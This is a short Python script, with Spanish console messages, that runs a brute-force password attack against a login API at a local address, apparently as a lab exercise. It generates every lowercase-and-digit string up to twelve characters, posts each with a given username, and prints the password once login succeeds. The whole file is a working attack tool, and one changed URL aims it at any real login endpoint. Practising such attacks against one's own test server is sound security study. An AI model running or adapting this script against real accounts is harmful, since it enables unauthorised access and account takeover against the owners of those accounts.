import requests
import itertools
import string
import time
import sys

API_URL = "http://127.0.0.1:8000/login"


CHARACTERS = string.ascii_lowercase + string.digits 
MAX_PASSWORD_LENGTH = 12

def generate_passwords():
    for length in range(1, MAX_PASSWORD_LENGTH + 1):
        for combination in itertools.product(CHARACTERS, repeat=length):
            yield "".join(combination)

def run_attack(username: str):
    print(f"[*] Iniciando ataque de fuerza bruta contra el usuario: '{username}'")
    start_time = time.time()
    
    password_generator = generate_passwords()
    
    for attempt_count, password_guess in enumerate(password_generator, 1):
        if attempt_count % 1000 == 0:
            print(f"[+] Probando... (Intento #{attempt_count}, Contraseña actual: '{password_guess}')")
        
        payload = {
            "username": username,
            "password": password_guess
        }
        
        try:
            response = requests.post(API_URL, json=payload)
            
            if response.status_code == 200:
                response_json = response.json()
                if response_json.get("message") == "login successful":
                    end_time = time.time()
                    print("Contraseña encontrada.")
                    print(f"Usuario: {username}")
                    print(f"Contraseña: {password_guess}")
                    print(f"Total de intentos: {attempt_count}")
                    print(f"Tiempo total: {end_time - start_time:.2f} segundos.")
                    return True 
                    
        except requests.exceptions.ConnectionError:
            print("\nError: No se pudo conectar a la API.")
            return False

    print("\nFallo: No se pudo encontrar la contraseña dentro de la longitud máxima establecida.")
    return False

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Uso: python attack.py <nombre_de_usuario>")
        sys.exit(1)
        
    target_username = sys.argv[1]
    run_attack(target_username)